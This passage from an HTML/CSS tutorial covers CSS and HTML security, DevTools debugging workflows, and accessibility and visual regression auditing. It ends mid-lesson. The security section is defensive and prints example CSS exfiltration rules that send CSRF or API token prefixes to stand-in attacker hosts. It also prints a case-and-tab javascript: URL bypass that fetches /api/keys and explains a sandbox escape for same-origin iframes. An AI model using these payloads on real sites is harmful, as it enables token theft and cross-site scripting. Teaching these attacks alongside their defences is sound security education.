    forced-color-adjust: none; /* Preserves literal product color cleanly in High Contrast Mode */
}
```

---

<a id="41-html-and-css-security-and-privacy"></a>

## 41. HTML & CSS Security: XSS Surfaces, CSP, `:visited` Privacy & Clickjacking

### Theory

- **Strict Style CSP** `style-src 'self' 'nonce-...'` <!-- great -->
- **Anti-Clickjacking Header** `frame-ancestors 'none'` <!-- great -->
- **`:visited` `getComputedStyle`** `Lies (:link Color) for Privacy!` <!-- great -->
- **Untrusted User CSS Injection** `Exfiltrates CSRF Tokens!` <!-- bad -->

Even with zero JavaScript execution allowed, raw HTML attributes and attacker-controlled CSS stylesheets carry real security and privacy attack surfaces: **CSS Attribute-Selector Exfiltration**, **Clickjacking (`opacity: 0` iframe overlays)**, **`javascript:` URL XSS**, and **`:visited` Browser-History Sniffing**.

1. **Why User-Supplied CSS Is Security-Sensitive (CSS Exfiltration Attack):**
   - Suppose a multi-tenant profile page blocks `<script>` via CSP (`script-src 'none'`), yet lets users inject custom `<style>` rules onto a page containing `<input type="hidden" name="csrf" value="a9f3...">`!
   - An attacker writes `input[name="csrf"][value^="a"] { background-image: url("https://evil.example/leak?c=a"); }` for every hex prefix (`a..f, 0..9`) — exfiltrating CSRF tokens or private DOM attribute values over outbound image fetches with **zero JavaScript**!
   - **Defences:** Never inject untrusted user CSS onto authenticated app origins; enforce **Content-Security-Policy (CSP)** restricting both `style-src 'self'` (no `'unsafe-inline'`) AND `img-src 'self'` / `connect-src 'self'` / `font-src 'self'`, and avoid echoing secrets into HTML `value="..."` attributes when HttpOnly `SameSite` cookies or JS memory stores suffice!
2. **HTML XSS Surfaces Beyond `<script>`:**
   - **Protocol Injection (`<a href="javascript:...">` & `<iframe srcdoc="...">`):** Control characters (`java\nscript:...` or `&#x6A;avascript:`) bypass naive regex blacklists! Always validate user URLs with an explicit **protocol allowlist** (`https:`, `http:`, `mailto:`) via `new URL(input, base).protocol`!
   - **Dangerous SVG Uploads:** Serving user-uploaded `.svg` files inline or directly from your main app origin with `Content-Type: image/svg+xml` executes embedded `<script>` and `onload` handlers under your app's cookies! Always serve user uploads from a separate sandboxed asset domain (or `<img src="avatar.svg">`, which disables script execution inside SVG, plus `Content-Disposition: attachment` / `sandbox` headers).
3. **Clickjacking (UI Redressing) & `<iframe sandbox>`:**
   - An attacker frames your `"Delete Account"` page inside an **`opacity: 0; position: fixed`** `<iframe>` stacked directly over a fake `"Claim Free Prize"` button so the victim clicks *your* authenticated button unknowingly!
   - **Defences:** Serve HTTP CSP **`Content-Security-Policy: frame-ancestors 'none'`** (or `'self'`, superseding `X-Frame-Options: DENY`). Conversely, when *you* embed untrusted third-party previews, lock `<iframe sandbox="">` (granting minimal flags — and **never combine `allow-scripts` + `allow-same-origin` on a same-origin iframe**, because the framed script can reach up to `window.parent` and strip its own `sandbox` attribute!).
4. **Why `:visited` Restricts CSS Properties & Lies in `getComputedStyle()`:**
   - In the 2000s, malicious sites rendered 10,000 hidden bank/health links with `a:visited { background-image: url(...); width: 200px; }` and read `offsetWidth` or `getComputedStyle(a).color` in 5 milliseconds to steal a visitor's entire browsing history!
   - Modern browsers enforce **`:visited` Privacy Isolation** (plus partitioned triple-key `:visited` caches): `a:visited` can **only** modify solid color properties (`color`, `background-color`, `border-color`, `outline-color`, SVG `fill`/`stroke` — zero `background-image`, zero `opacity`, zero box dimensions!), and **`getComputedStyle(link).color` ALWAYS lies and returns the unvisited `:link` color** to JavaScript!

```text
Example 1: CSS Attribute-Selector Secret Exfiltration & Why CSP Stops It

Page DOM:  <input name="api_token" value="sk_7b...">

Injected Untrusted CSS:
  input[name="api_token"][value^="sk_7"] {
      background: url("https://attacker.example/steal?prefix=sk_7");
  }

How Strict CSP Defeats Both Stages:
  Content-Security-Policy: default-src 'self'; style-src 'self' 'nonce-r4nd0m'; img-src 'self' data:; frame-ancestors 'none';
  --> Stage 1 blocked: injected <style> lacks server nonce -> rejected before CSSOM parse!
  --> Stage 2 blocked: even if CSS parsed, img-src 'self' blocks outbound request to attacker.example!
```

> **Analogy** 🕵️
>
> **Picture it — one-way tinted glass (`:visited` & Clickjacking)**
>
> **Clickjacking** tapes invisible carbon paper (`opacity: 0` iframe) over a bank check while telling you you're signing a birthday card — `frame-ancestors 'none'` refuses to let anyone slide your bank check inside their clipboard. And **`:visited` privacy** puts one-way glass between the browser painter and JavaScript: the human user sees the purple visited link on screen, while JavaScript (`getComputedStyle`) only ever sees a dummy blue reflection so scripts can never spy on where you've browsed.

> **Interactive animation:** `t41-css-security-privacy`

```javascript
// Hardened href allowlist validator stripping ASCII control/whitespace obfuscation ("java\nscript:")
function isSafeHref(rawHref) {
    const cleaned = String(rawHref)
        .replace(/[\u0000-\u0020]+/g, "")
        .toLowerCase();
    return (
        cleaned.startsWith("https://") ||
        cleaned.startsWith("http://") ||
        cleaned.startsWith("mailto:") ||
        cleaned.startsWith("/") ||
        cleaned.startsWith("#")
    );
}

console.log(isSafeHref("  java\nscript:alert(1)"));       // false
console.log(isSafeHref("https://techtoday.example/docs")); // true
```

- **Strength — Nonce-based CSP (`style-src 'self' 'nonce-...'`) + `frame-ancestors 'none'` closes entire classes of CSS injection and UI redressing at the browser engine level.** Zero client-side sanitization regex fragility.
- **Weakness — `<meta http-equiv="Content-Security-Policy">` CANNOT set `frame-ancestors` or `sandbox`!** Per the W3C CSP spec, `frame-ancestors` is **ignored inside `<meta>` tags** (because framing happens before HTML body/head finishes) — you **must** send `frame-ancestors` as an **HTTP response header**!

> **Warning**
>
> Never write `<iframe src="/untrusted-preview.html" sandbox="allow-scripts allow-same-origin">` when `/untrusted-preview.html` is served from **your own origin**! Same-origin + `allow-scripts` lets code inside the iframe execute `window.frameElement.removeAttribute("sandbox")` and reload itself completely unsandboxed! Host untrusted HTML previews on an isolated sandbox domain (`usercontent-sandbox.example`) or omit `allow-same-origin`.

### Questions

1. Fix a Bypassable `href` Blacklist & Unsandboxed User-Bio Preview Iframe

```text
Scenario: A developer profile page renders a user's `websiteUrl` after checking `!url.startsWith("javascript:")` and embeds a user-authored HTML README inside `<iframe src="/preview/readme" sandbox="allow-scripts allow-same-origin">`.
Identify BOTH critical vulnerabilities and replace them with safe allowlist + isolated sandbox patterns.
```

#### 1. Baseline: `startsWith("javascript:")` Blacklist + Same-Origin `allow-scripts allow-same-origin` **2 Full Account-Takeover XSS Flaws**

`"  Java\tScript:alert(1)"` bypasses `.startsWith("javascript:")` because browsers strip leading spaces/tabs and match scheme case-insensitively; and same-origin `allow-scripts allow-same-origin` breaks out of `<iframe sandbox>` in 1 line!

```html
<!-- Exploit 1: leading tab + uppercase bypasses naive blacklist! -->
<a href="	JavaScript:fetch('/api/keys')">Visit My Portfolio</a>

<!-- Exploit 2: same-origin script deletes its own sandbox attribute via window.frameElement! -->
<iframe src="/preview/readme" sandbox="allow-scripts allow-same-origin"></iframe>
```

```javascript
const maliciousUrl = "\tJavaScript:alert(1)";
console.log(!maliciousUrl.startsWith("javascript:")); // true (BYPASSED naive blacklist!)
```

#### 2. Optimal: `URL` Protocol Allowlist (`https:` / `http:`) + Opaque-Origin `<iframe sandbox="">` **Zero Script Execution or Sandbox Escape**

Parse with the native WHATWG `URL` parser, allow strictly `https:` and `http:`, and embed untrusted HTML inside `<iframe sandbox="">` (zero flags = scripts blocked AND unique opaque origin!).

```html
<a href="https://ada.example" rel="noopener noreferrer">Visit My Portfolio</a>

<!-- Empty sandbox="" enforces unique opaque null origin + disables scripts, forms, and popups completely -->
<iframe
    title="README preview"
    srcdoc="<p>Sanitized static README preview</p>"
    sandbox=""
    referrerpolicy="no-referrer"
    loading="lazy"></iframe>
```

```javascript
function sanitizeExternalUrl(input) {
    try {
        const parsed = new URL(input);
        return parsed.protocol === "https:" || parsed.protocol === "http:" ? parsed.href : "#";
    } catch {
        return "#";
    }
}

console.log(sanitizeExternalUrl("\tJavaScript:alert(1)")); // "#"
console.log(sanitizeExternalUrl("https://ada.example/cv")); // "https://ada.example/cv"
```

> **Interactive animation:** `q41-security-defences`

2. Diagnose Why `a:visited { opacity: 0.5; background-image: url(check.svg); }` Fails Silently in Every Browser

```text
Scenario: A documentation checklist tries to dim visited lesson links with `a:visited { opacity: 0.55; }` and show a checkmark via `a:visited::after { background-image: url("/check.svg"); }`, plus verify visited state in JS with `getComputedStyle(link).opacity`.
Explain why ALL THREE fail intentionally and build a privacy-compliant `:visited` visual indicator (or explicit `localStorage` completion tracker).
```

#### 1. Baseline: Forbidden `:visited` Properties (`opacity` + `background-image`) **Silently Ignored by Browser Engine**

Allowing `background-image` would ping `/check.svg` on the server to leak browsing history, and allowing `opacity`/layout changes would leak via timing/compositing attacks.

```css
.lesson-link-broken:visited {
    opacity: 0.55; /* IGNORED by browser privacy engine! */
    background-image: url("/check.svg"); /* BLOCKED to prevent network history leak! */
}
```

#### 2. Optimal: Non-Transparent `color` / `border-color` on `:visited` (With Opaque Base Alpha!) **Works Cleanly Within Privacy Model**

Another subtle `:visited` spec rule: `:visited` **cannot change a color's alpha channel** from `transparent` (`alpha = 0`) to opaque! Always declare an **opaque (`alpha = 1`) base `border-color`** matching the card surface (`#11151a`) on `:link`, then swap its RGB channels to `#c084fc` on `:visited`!

```html
<a class="lesson-link" href="/study/html-css/box-model">7. The Box Model</a>
<!-- Unvisited: teal text + invisible #11151a border | Visited: violet text + crisp violet left accent! -->
```

```css
.lesson-link:link {
    color: #2dd4bf;
    /* Must have alpha = 1 (matching #11151a card bg, NOT `transparent`!) so :visited is allowed to recolor it! */
    border-inline-start: 3px solid #11151a;
    padding-inline-start: 0.625rem;
}

.lesson-link:visited {
    color: #c084fc;
    border-inline-start-color: #c084fc;
}
```

3. Why `<meta http-equiv="Content-Security-Policy" content="frame-ancestors 'none'">` Leaves Clickjacking Wide Open

```text
Scenario: A security audit flags your `/settings/delete-org` route as vulnerable to Clickjacking (`opacity: 0` iframe overlay) even though `<meta http-equiv="Content-Security-Policy" content="frame-ancestors 'none'">` is present in `<head>`. Fix the delivery layer.
```

#### 1. Baseline: `frame-ancestors` Inside HTML `<meta>` Tag **Browser Prints Console Warning & Ignores It!**

CSP Level 3 explicitly forbids `frame-ancestors`, `report-uri`, and `sandbox` inside `<meta http-equiv>`, leaving framing completely unrestricted!

```html
<!-- BROKEN: Browser logs "The Content Security Policy directive 'frame-ancestors' is ignored when delivered via a <meta> element." -->
<meta http-equiv="Content-Security-Policy" content="frame-ancestors 'none'" />
```

```javascript
const deliveredViaMeta = true;
const frameAncestorsEnforced = !deliveredViaMeta;
console.log(frameAncestorsEnforced); // false (Clickjacking STILL possible!)
```

#### 2. Optimal: HTTP Response Header `Content-Security-Policy: frame-ancestors 'none'` **Enforced Before Bytes Render**

Configure your reverse proxy / edge server (Nginx, Cloudflare, FastAPI, Express) to emit `frame-ancestors 'none'` on the HTTP response header!

```bash
# Verify anti-clickjacking HTTP response header via curl
curl -sI https://app.acme.example/settings/delete-org | grep -i "content-security-policy"
# content-security-policy: default-src 'self'; frame-ancestors 'none'; base-uri 'self'
```

```javascript
function buildSecurityHeaders(nonce) {
    return {
        "Content-Security-Policy": [
            "default-src 'self'",
            `style-src 'self' 'nonce-${nonce}'`,
            "img-src 'self' data:",
            "frame-ancestors 'none'",
            "base-uri 'self'",
        ].join("; "),
        "X-Content-Type-Options": "nosniff",
    };
}

console.log(buildSecurityHeaders("9f82a1")["X-Content-Type-Options"]); // nosniff
```

---

<a id="unit-8"></a>

## Unit 8 — Debugging, Testing & Mastery Playbooks

Systematic DevTools root-cause workflows, automated visual & accessibility verification, defensive production CSS patterns, an end-to-end architecture walkthrough, and the complete Cheat Sheet & Decision Playbook.

---

<a id="42-devtools-mastery-for-html-and-css"></a>

## 42. DevTools Mastery: Cascade Inspector, Grid/Flex Overlays, Layers & Paint Diagnostics

### Theory

- **Why Did Rule X Lose?** `Computed Tab -> Expand Property` <!-- great -->
- **Track & Subgrid Lines** `DOM Badge [grid] / [subgrid]` <!-- great -->
- **Spot Repaint Storms** `Rendering -> Paint Flashing` <!-- great -->
- **Simulate `:hover` / `forced-colors`** `Styles :hov + Rendering Emulation` <!-- great -->

Guessing by randomly tossing `display: flex`, `width: 100%`, and `z-index: 999` at a broken layout wastes hours. Senior frontend engineers diagnose *any* HTML or CSS bug in **under 60 seconds** using five targeted browser DevTools workflows.

1. **Workflow 1 — Computed Cascade & `@layer` Tree ("Why Is My Property Crossed Out?"):**
   - Open **Elements → Computed** (not just Styles!), search the exact property (`color`, `display`, `width`), and **expand the disclosure arrow** next to it: DevTools lists every competing rule from **highest cascade winner down to losers**, showing the exact file, line number, `@layer`, and specificity!
   - Open the **Layers** 3D/tree view to inspect your exact `@layer` precedence order and spot accidental **unlayered** stylesheets sitting above `@layer utilities`.
   - When an authored property like `width: 240px` or `top: 12px` is dimmed with an **`ⓘ` info badge**, hover the `ⓘ`: Chrome/Firefox DevTools explains the exact CSS spec invariant blocking it (*"`width` has no effect on `display: inline` elements"* or *"`align-content` has no effect on single-line `flex-wrap: nowrap` containers"*!).
2. **Workflow 2 — Persistent Grid, Subgrid, Flex & Container Overlays:**
   - Click the **`[grid]`**, **`[subgrid]`**, **`[flex]`**, or **`[container]`** pill badges right on DOM nodes in the Elements tree (or open the **Layout** sub-pane to turn on **multiple overlays simultaneously** in distinct colors!). Inspect positive/negative line numbers (`1..-1`), named grid areas, `fr` vs `px` resolved track sizes, and `gap` hatching visually on page.
3. **Workflow 3 — Finding the 1 Culprit Causing an Unwanted Horizontal Page Scrollbar:**
   - Instead of hunting blindly through 400 elements, run a 1-line DevTools Console rect scan filtering elements where `el.getBoundingClientRect().right > document.documentElement.clientWidth` (or toggle temporary `outline: 1px solid red` — never `border: 1px`, which adds `2px` and creates false positives!).
4. **Workflow 4 — Pseudo-State Pinning, Media/Theme Emulation & Accessibility Tree View:**
   - Click **`:hov`** in Styles to pin `:hover`, `:focus`, `:focus-visible`, `:focus-within`, or `:active` simultaneously while inspecting disappearing tooltips!
   - Open **Command Menu (`Cmd/Ctrl + Shift + P` → "Show Rendering")** to emulate **`prefers-color-scheme`**, **`prefers-reduced-motion`**, **`forced-colors: active`**, **`@media print`**, and **vision deficiencies (protanopia / deuteranopia / blurred vision)** in one click without touching OS settings!
   - Switch Elements' right pane to the **Accessibility Tree** tab to read the exact computed **Role**, **Accessible Name** provenance (`aria-labelledby` vs contents), and keyboard focusability of every node!
5. **Workflow 5 — Paint Flashing, Layout Shift Regions & Layers 3D View:**
   - In **Rendering**, enable **Paint flashing** (green rectangles highlight main-thread repaints — a compositor `transform` animation shows **zero green flashes**, whereas `left`/`background-position` flashes bright green every frame!) and **Layout Shift Regions** (blue flashes pinpoint exact CLS culprits on load!).

```text
Example 1: 60-Second DevTools Root-Cause Triage Tree

Symptom                                      Exact DevTools Tool (0 Guessing!)
---------------------------------------------------------------------------------------------------
1. "My CSS rule isn't applying!"         --> Computed tab -> expand property -> check @layer / specificity / ⓘ badge
2. "Mystery horizontal page scrollbar!"  --> Console `getBoundingClientRect().right > clientWidth` scan
3. "Tooltip vanishes when I move mouse!" --> Styles `:hov` -> pin `:hover` + `:focus-within` (or F8 pause in Sources)
4. "Grid columns aren't equal width!"    --> Click `[grid]` badge -> Layout pane -> Show track sizes (`1fr` vs `minmax(0,1fr)`)
5. "Animation drops below 60fps!"        --> Rendering -> Paint flashing (green = repaint) + Performance -> Forced reflow
```

> **Analogy** 🩺
>
> **Picture it — X-ray & stethoscope vs exploratory surgery**
>
> Editing CSS randomly to see what moves is exploratory surgery in the dark. DevTools' **Computed Cascade**, **`[grid]` track overlays**, **Accessibility Tree**, and **Paint Flashing** are an instant live MRI: you see the exact constraint failing before you change a single line of code.

> **Interactive animation:** `t42-devtools-diagnostics`

```javascript
// Drop-in DevTools Console diagnostic logic: pinpoints exact DOM elements overflowing the viewport
function findOverflowCulprits(viewportWidth, elementRects) {
    return elementRects
        .filter((r) => r.right > viewportWidth || r.left < 0)
        .map((r) => `${r.selector}(+${Math.round(r.right - viewportWidth)}px)`);
}

console.log(
    JSON.stringify(
        findOverflowCulprits(390, [
            { selector: "header.site-nav", left: 0, right: 390 },
            { selector: "div.hero-glow-orb", left: 0, right: 442 },
            { selector: "pre.raw-json", left: 0, right: 610 },
        ])
    )
); // ["div.hero-glow-orb(+52px)","pre.raw-json(+220px)"]
```

- **Strength — Rendering tab emulates `@media print`, `forced-colors: active`, and `prefers-reduced-motion: reduce` live on macOS/Linux.** You can debug Windows High Contrast Mode and print pagination right inside macOS Chrome DevTools!
- **Weakness — Debugging overflow by adding `* { border: 1px solid red; }` mutates layout widths!** Adding `1px` borders across nested elements inflates widths and *causes* new overflow; always use **`* { outline: 1px solid rgb(244 63 94 / 0.4); }`** (0px layout impact!) or `getBoundingClientRect()` scanning.

> **Tip**
>
> Need to inspect a JS-driven popover that closes the instant your mouse clicks inside DevTools? Open the popover in the page, then press **`F8`** (or `Cmd + \` on macOS while **Sources** panel is open) to **pause JavaScript execution** — `blur`/`mouseleave` handlers freeze completely while you inspect HTML & CSS freely in Elements!

### Questions

1. Hunt Down a Ghost `52px` Horizontal Scrollbar on Mobile Without Mutating Box Widths

```text
Scenario: On a `390px` mobile screen, your landing page scrolls horizontally to `442px`, leaving a `52px` blank strip down the entire right side of the site. Some teammate suggests `* { border: 1px solid red }` to find it, which suddenly shifts every grid column and creates 14 new wrapping bugs!
Write the zero-reflow diagnostic snippet + non-invasive CSS outline rule, and fix the decorative `.hero-glow-orb` culprit.
```

#### 1. Baseline: `* { border: 1px solid red }` Diagnostic Hack **Mutates Box Sizes & Creates False Positives**

Adding `2px` per nested element (`10` levels deep = `+20px`!) breaks tight layouts and hides the real culprit.

```css
/* Anti-pattern diagnostic: alters box geometry across the entire DOM! */
* {
    border: 1px solid red;
}
```

#### 2. Optimal: Non-Layout `outline` Overlay + `clientWidth` Rect Scanner + `overflow-x: clip` Fix **Pinpoints Exact Node in 2 Seconds**

Scan `document.querySelectorAll("*")` against `document.documentElement.clientWidth` in Console, and clip the decorative `.hero-glow` with `overflow-x: clip` (so `position: sticky` headers keep working!).

```css
/* Safe visual wireframe: outline consumes 0.00px of box layout! */
.debug-wireframe * {
    outline: 1px solid rgb(56 189 248 / 0.35);
}

/* Production fix on decorative hero wrapper (overflow-x: clip preserves descendant position: sticky!) */
.hero-section {
    position: relative;
    overflow-x: clip;
}
```

```javascript
// Paste directly in DevTools Console on any page with an unexplained horizontal scrollbar:
function scanViewportOverflow(docWidth, nodes) {
    return nodes
        .filter((n) => n.rectRight > docWidth)
        .map((n) => ({ tag: n.tag, overflowPx: n.rectRight - docWidth }));
}

console.log(
    JSON.stringify(
        scanViewportOverflow(390, [
            { tag: "main", rectRight: 390 },
            { tag: "div.hero-glow-orb", rectRight: 442 },
        ])
    )
); // [{"tag":"div.hero-glow-orb","overflowPx":52}]
```

> **Interactive animation:** `q42-devtools-triage`

2. Diagnose Inactive CSS Declarations Flagged by DevTools `ⓘ` Spec-Invariant Warnings

```text
Scenario: A junior developer reports three "browser bugs" where valid-looking CSS properties do nothing at all:
  1. `span.badge { width: 120px; margin-top: 16px; }` -> stays 42px wide with 0px top margin!
  2. `.toolbar { display: flex; align-content: center; height: 64px; }` -> items stay stuck at the top instead of centering vertically!
  3. `.sticky-card { z-index: 50; }` (on a normal block child) -> ignores `z-index: 50`!
State the exact CSS spec rule behind each DevTools `ⓘ` warning and fix all three cleanly.
```

#### 1. Baseline: Mismatched Display/Wrap Prerequisites **All 3 Properties Silently Inert**

Each property requires a specific formatting-context mode that isn't active on the element.

```css
/* 1. Inline elements ignore width, height, and vertical margins */
span.badge-bug { width: 120px; margin-top: 16px; }

/* 2. align-content only spaces MULTIPLE flex lines (flex-wrap: wrap); single-line uses align-items! */
.toolbar-bug { display: flex; align-content: center; height: 64px; }

/* 3. z-index is inert on position: static blocks outside Flex/Grid parents */
.card-bug { z-index: 50; }
```

#### 2. Optimal: Match Each Property to Its Formatting-Context Prerequisite **All 3 Active & Clean**

Use `inline-flex`/`inline-block` on `<span>`, `align-items: center` on single-line Flex rows, and `position: relative` (or Flex/Grid item context) when setting `z-index`.

```css
/* Fix 1: inline-flex honors inline-size, block-size, and vertical margins */
span.badge {
    display: inline-flex;
    justify-content: center;
    inline-size: 120px;
    margin-block-start: 16px;
}

/* Fix 2: align-items centers items along the cross-axis of a single flex line */
.toolbar {
    display: flex;
    align-items: center;
    block-size: 64px;
}

/* Fix 3: position: relative activates z-index without disturbing normal-flow geometry */
.elevated-card {
    position: relative;
    z-index: 50;
}
```

3. Verify Compositor-Only Motion vs Main-Thread Paint Regressions via DevTools Paint Flashing

```text
Scenario: Your team animated a active-tab pill indicator using `border-bottom-color` + `left`, and battery drain spiked on laptops. Explain what DevTools Rendering -> **Paint flashing** & **Layers** panels show before vs after migrating to a single sliding `transform: translateX()` indicator bar.
```

#### 1. Baseline: Animating `left` on Active Tab Indicator **Continuous Green Paint Flashing**

Every frame flashes green in DevTools Paint Flashing because changing `left` triggers Layout + Repaint across the tab bar.

```css
.tab-underline-slow {
    position: absolute;
    bottom: 0;
    left: calc(var(--active-idx, 0) * 120px);
    width: 120px;
    height: 2px;
    transition: left 200ms ease; /* Flashes BRIGHT GREEN every frame in Paint Flashing! */
}
```

#### 2. Optimal: `transform: translateX(calc(var(--active-idx) * 100%))` **0 Green Paint Flashes**

Translating a fixed-width bar via `transform: translateX()` moves the existing GPU texture with **zero** green repaint flashes after initial layer paint!

```html
<div class="tab-rail" style="--active-idx: 2">
    <span class="tab-indicator" aria-hidden="true"></span>
</div>
<!-- DevTools Paint Flashing: 0 green flashes during 200ms transition! -->
```

```css
.tab-indicator {
    position: absolute;
    inset: auto auto 0 0;
    inline-size: 120px;
    block-size: 2px;
    background: #2dd4bf;
    transform: translateX(calc(var(--active-idx, 0) * 100%));
    transition: transform 200ms cubic-bezier(0.22, 1, 0.36, 1);
}
```

---

<a id="43-visual-regression-a11y-auditing-and-supports"></a>

## 43. Visual Regression, Automated/Manual a11y Auditing & `@supports` Strategy

### Theory

- **Property Feature Query** `@supports (anchor-name: --a)` <!-- great -->
- **Selector Feature Query** `@supports selector(:has(> img))` <!-- great -->
- **Automated `axe-core` Catch Rate** `~30–57% of Real a11y Issues!` <!-- ok -->
- **`@supports not (...)` Legacy Trap** `Fails if @supports Unsupported!` <!-- ok -->

Shipping resilient HTML and CSS across Chrome, Safari, Firefox, mobile WebViews, and assistive technologies combines three engineering habits: **Positive `@supports` Progressive Enhancement**, **Deterministic Visual Regression Testing**, and knowing **what automated `axe-core` accessibility linters CANNOT catch**.

1. **Progressive Enhancement With `@supports` (Property & `selector()` Queries):**
   - **Rule 1 — Always author the universally supported fallback FIRST, then enhance inside positive `@supports (...)`!** Avoid putting critical fallback styles inside `@supports not (display: subgrid)`: if an older embedded WebView doesn't understand `@supports` or a newer `selector(...)` function syntax, it skips `@supports not (...)` completely!
   - **Property test:** `@supports (text-wrap: balance) { ... }` or `@supports (backdrop-filter: blur(8px)) { ... }` (providing a higher-opacity `#11151af0` solid fallback outside `@supports` and lowering alpha to `#11151ab8` *only inside* `@supports (backdrop-filter: blur(12px))` so fallback browsers stay readable!).
   - **Selector test:** **`@supports selector(:has(> img))`** tests whether the engine parses a modern selector before applying dependent layout overrides!
2. **Automated vs Manual Accessibility Auditing (The `57%` Ceiling):**
   - Automated CI tools (**Playwright + `@axe-core/playwright`**, Lighthouse) reliably catch deterministic DOM violations: missing `<img alt>`, missing `<label>`, duplicate IDs, skipped headings, focusable `aria-hidden="true"`, and static WCAG text-contrast ratios (~30–57% of total WCAG issues by volume).
   - **What automated scanners CANNOT catch (requiring a 2-minute keyboard + screen-reader check!):**
     1. *Meaningless alt text* (`alt="image_final_v2.png"` passes `axe-core` with 100/100!).
     2. *Broken keyboard traps, illogical visual vs `Tab` order (`grid-auto-flow: dense`), or focus dropping to `<body>` after closing a modal.*
     3. *Missing `:focus-visible` outlines or hover-only unreachable controls.*
     4. *Silent `aria-live` toasts or nonsensical custom widget arrow-key UX.*
3. **Flake-Free Visual Regression Testing (`toHaveScreenshot()` in Playwright):**
   - Visual snapshot diffs fail flakily in CI unless your test harness enforces four deterministic rules:
     1. Freeze CSS animations/transitions (`animations: "disabled"` in Playwright) so frames aren't snapped mid-fade.
     2. Wait for web fonts (`await document.fonts.ready`) before capturing pixels.
     3. Mock non-deterministic timestamps, avatars, and random metrics.
     4. Test at least **3 viewports + 2 themes + `200%` large font (`font-size: 32px` on root)** to catch overflow regressions automatically on every PR!

```text
Example 1: The Safe Frosted-Glass `@supports` Coupling Pattern

WRONG (unreadable 40% transparent header when `backdrop-filter` is unsupported or disabled by OS Reduce Transparency!):
  .nav { background: rgb(17 21 26 / 0.4); backdrop-filter: blur(12px); }

RIGHT (95% opaque legible base -> lowers alpha to 68% ONLY when `backdrop-filter` actually works!):
  .nav { background: rgb(17 21 26 / 0.95); }
  @supports (backdrop-filter: blur(12px)) {
      .nav { background: rgb(17 21 26 / 0.68); backdrop-filter: blur(12px); }
  }
```

> **Analogy** 🧗
>
> **Picture it — climbing belay rope (`@supports`) & spellchecker vs editor (`axe-core`)**
>
> **Positive `@supports`** builds solid stairs everyone can walk up first, and opens the express escalator *only* when power is confirmed — never locking the stairs behind an electronic sensor (`@supports not`). And **`axe-core`** is a spellchecker: `"Their going two the bank"` scores **100% zero spelling errors**, yet still requires a human reader (a 60-second `Tab`-key + VoiceOver walk) to verify the sentence actually makes sense!

> **Interactive animation:** `t43-supports-and-auditing`

```javascript
// Demonstrates why coupled properties (low-alpha bg + backdrop-filter) MUST live inside positive @supports together
function computeHeaderReadability(supportsBackdropBlur, pattern) {
    if (pattern === "uncoupled") {
        // Low 0.40 alpha without blur smears scrolling text directly underneath!
        return supportsBackdropBlur ? "legible-frosted" : "UNREADABLE-text-collision";
    }
    // Coupled positive @supports keeps 0.95 alpha fallback when blur is unavailable!
    return supportsBackdropBlur ? "legible-frosted" : "legible-opaque-fallback";
}

console.log(computeHeaderReadability(false, "uncoupled")); // UNREADABLE-text-collision
console.log(computeHeaderReadability(false, "coupled"));   // legible-opaque-fallback
```

- **Strength — Coupling dependent declarations inside `@supports` prevents half-applied broken UIs.** Never apply half of a 2-property visual contract outside the `@supports` gate that validates the second half!
- **Weakness — A `100` Lighthouse Accessibility score is a floor, not proof of WCAG conformance.** You can build a completely unusable `div`-only page with `tabindex="-1"` everywhere and `alt="spacer"` on key charts and still score `100` in automated Lighthouse!

> **Tip**
>
> Also check **`@media (prefers-reduced-transparency: reduce)`** on frosted-glass headers! Users who enable OS *"Reduce Transparency"* in macOS/Windows accessibility settings explicitly need solid opaque `0.96+` surfaces instead of `0.65` translucent glass!

### Questions

1. Build a Coupled `@supports` + `prefers-reduced-transparency` Frosted Sticky Navbar That Never Renders Illegible Text

```text
Scenario: A sticky top navbar uses `background: rgb(15 23 42 / 0.55); backdrop-filter: blur(14px)`. When `backdrop-filter` is unsupported or a user enables macOS "Reduce Transparency", white navbar links collide directly over white scrolling article text (`1.1:1` contrast)!
Refactor using coupled positive `@supports` + `prefers-reduced-transparency`.
```

#### 1. Baseline: Unconditional `0.55` Alpha Background **Text-Over-Text Collision Without Blur**

Without an active Gaussian blur behind it, `0.55` alpha turns scrolling body paragraphs into illegible visual static behind nav links!

```html
<header class="glass-nav-fragile">
    <nav aria-label="Main"><a href="/docs">Documentation</a></nav>
</header>
```

```css
.glass-nav-fragile {
    background: rgb(15 23 42 / 0.55);
    backdrop-filter: blur(14px);
}
```

#### 2. Optimal: Solid `0.96` Base → `@supports (backdrop-filter: blur(14px))` Inside `prefers-reduced-transparency: no-preference` **100% Legible Everywhere**

Default to a near-opaque `#0f172af5` bar, and drop alpha to `0.68` + `blur(14px)` strictly when **both** browser support and user transparency comfort hold!

```html
<header class="glass-nav">
    <nav aria-label="Main"><a href="/docs">Documentation</a></nav>
</header>
<!-- Always >= 8:1 legible contrast whether blur works, fails, or user enabled OS Reduce Transparency! -->
```

```css
.glass-nav {
    position: sticky;
    inset-block-start: 0;
    z-index: 50;
    background: rgb(15 23 42 / 0.96);
    border-bottom: 1px solid rgb(255 255 255 / 0.08);
}

@media (prefers-reduced-transparency: no-preference) {
    @supports (backdrop-filter: blur(14px)) {
        .glass-nav {
            background: rgb(15 23 42 / 0.68);
            backdrop-filter: blur(14px) saturate(140%);
        }
    }
}
```

> **Interactive animation:** `q43-supports-progressive`

2. Catch 3 Severe Accessibility Bugs That Score `100 / 100` in Automated `axe-core` / Lighthouse

```text
Scenario: A PR passes automated `axe-core` CI with **0 violations (100/100 Lighthouse)** on this card:
  `<div class="card"><img src="chart.png" alt="chart.png" /><div class="cta" onclick="buy()">Upgrade Plan</div></div>`
Identify the 3 severe human/WCAG failures that fooled the automated scanner and fix all 3!
```

#### 1. Baseline: Lighthouse-100 Markup That Completely Excludes Screen-Reader & Keyboard Users **False Sense of Security**

1. `alt="chart.png"` satisfies `axe`'s "non-empty `alt` attribute exists" rule while reading useless filename gibberish!
2. `<div onclick="buy()">` has no `role="button"`, so `axe` sees a harmless static text `<div>` — completely missing that it is an unreachable interactive CTA!
3. Zero keyboard `Tab` stop, zero `:focus-visible` state, and zero `Enter`/`Space` handling!

```html
<!-- Passes automated axe-core with ZERO errors while completely unusable via keyboard or VoiceOver! -->
<div class="card">
    <img src="/q4-latency.png" alt="q4-latency.png" width="400" height="200" />
    <div class="cta" onclick="openUpgrade()">Upgrade Plan</div>
</div>
```

```css
.cta {
    cursor: pointer;
    background: #2dd4bf;
}
```

#### 2. Optimal: Data-Summarizing `alt` Text + Real `<button type="button">` + Manual 5-Key Smoke Check **Genuinely Accessible**

